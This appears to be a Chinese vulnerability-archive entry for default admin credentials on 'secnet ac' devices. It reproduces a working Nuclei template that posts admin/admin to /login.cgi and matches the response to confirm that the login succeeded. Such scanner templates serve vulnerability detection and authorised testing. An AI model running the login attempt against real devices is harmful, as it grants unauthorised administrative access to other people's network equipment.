---
title: 'secnet-ac-default-password: secnet ac - Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: secnet ac
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/secnet-ac-default-login.yaml
biupoc_url: https://poc.biu.life/ti/YDr3byMlyckzqQEjve_FqIJ8yhbCQHfQFl5jBekX6rysxQ167CbTaYi2xia-l1u1yTQMqSNpqzsv_pnHYzIz_dYurHs7755qhAw5
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/secnet-ac-default-login.yaml
- https://s4e.io/tools/secnet-ac-default-login-scanner
- https://bbs.secnet.cn/post/t-30
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wayos/ac-weak-login.yaml
- https://www.ddosi.org/afrog/
---

# secnet-ac-default-password: secnet ac - Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YDr3byMlyckzqQEjve_FqIJ8yhbCQHfQFl5jBekX6rysxQ167CbTaYi2xia-l1u1yTQMqSNpqzsv_pnHYzIz_dYurHs7755qhAw5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：secnet ac
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

secnet ac default admin credentials were successful.fofa: secnet

## PoC

```yaml
id: secnet-ac-default-password

info:
  name: secnet ac - Default Admin Login
  author: ritikchaddha
  severity: high
  description: secnet ac default admin credentials were successful.
  reference:
    - https://bbs.secnet.cn/post/t-30
  metadata:
    max-request: 1
  tags: default-login,secnet,vuln

http:
  - raw:
      - |
        POST /login.cgi HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "window.open('index.htm"

      - type: word
        part: header
        words:
          - "ac_userid={{username}},ac_passwd="

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f92b241502c844d5b0b44d7c547d2faf3cc8fa2018236f96bbff70492e5d6a1a0220698f670afd53f6840f8d940222a6c52ef5c61885a5d6c68ee81640c987a2e820:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_secnet-ac-default-password-secnet-ac-default-admin-login.yaml`](../../pocs/2025/2025_secnet-ac-default-password-secnet-ac-default-admin-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/secnet-ac-default-login.yaml
- https://s4e.io/tools/secnet-ac-default-login-scanner
- https://bbs.secnet.cn/post/t-30
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wayos/ac-weak-login.yaml
- https://www.ddosi.org/afrog/
